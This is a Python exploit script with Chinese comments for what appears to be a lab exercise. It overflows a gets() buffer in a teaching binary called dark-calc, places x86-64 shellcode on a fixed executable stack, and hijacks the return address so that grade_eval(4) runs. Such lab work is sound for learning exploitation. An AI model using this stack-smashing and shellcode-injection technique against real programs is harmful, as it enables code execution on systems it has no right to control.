#!/usr/bin/env python3
"""Task 2: 栈空间执行 —— attack/dark-calc

目标：把 shellcode 写在栈上，劫持 input() 的返回地址跳到栈上执行，
      由 shellcode 调用 grade_eval(4)，输出 "Hope A will be your grade!"。

为什么可行：init_fixed_stack() 用
    mmap(0x721000000000, 0x802000, PROT_READ|PROT_WRITE|PROT_EXEC,
         MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE, -1, 0)
造了一块 RWX 的固定栈，__wrap_main 再把 rsp 设成 fixed_stack_top。
所以每次运行栈地址都一样，expression 永远落在 0x721000800fd0。

栈帧（input @ 0x401977）：
    expression = rbp-0x10 .. rbp
    saved rbp  = rbp
    return     = rbp+8

坑一：不要用 call rel32 调 grade_eval。rel 算出来是 0xFFC00AAD，
      中间那个 0x0a 是换行符，gets() 会当场把它当成输入结束。
      改用 push imm32 ; ret 完成跳转，imm32 里没有 0x0a。
坑二：push imm32 ; ret 之后进入 grade_eval 时 rsp%16 == 8，正好符合
      SysV ABI，printf 里的 movaps 不会裂。

栈在跳转瞬间：
    rsp = 0x721000800ff0
    push 4             -> rsp = 0x721000800fe8
    pop  rdi           -> rsp = 0x721000800ff0, rdi = 4
    push 0x401ad1      -> rsp = 0x721000800fe8   (grade_eval 的返回地址：main 中 call input 的下一条)
    push 0x401a87      -> rsp = 0x721000800fe0   (grade_eval 入口)
    ret                -> rsp = 0x721000800fe8, rip = 0x401a87   (rsp%16 == 8 ✓)

grade_eval 打印完 leave; ret 回到 0x401ad1，main 继续跑，
下一轮 gets() 读到 EOF 打印 42_is_The_Ànswer 后 exit(0)。
"""
import struct
import sys

SHELLCODE_ADDR = 0x721000800FD0   # = expression 的地址，固定栈
RET_SLOT       = 0x18             # expression 起点到返回地址的偏移

sc  = b'\x6a\x04'                  # push 4
sc += b'\x5f'                      # pop  rdi                  -> rdi = 4（第 1 个参数）
sc += b'\x68\xd1\x1a\x40\x00'      # push 0x401ad1             -> grade_eval 的返回地址
sc += b'\x68\x87\x1a\x40\x00'      # push 0x401a87             -> grade_eval 的入口
sc += b'\xc3'                      # ret

assert b'\x0a' not in sc, "shellcode 里不能有 0x0a，gets() 会截断"

payload  = sc
payload += b'A' * (RET_SLOT - len(sc))            # 补齐到返回地址
payload += struct.pack('<Q', SHELLCODE_ADDR)      # 返回地址 -> 栈上的 shellcode

sys.stdout.buffer.write(payload)
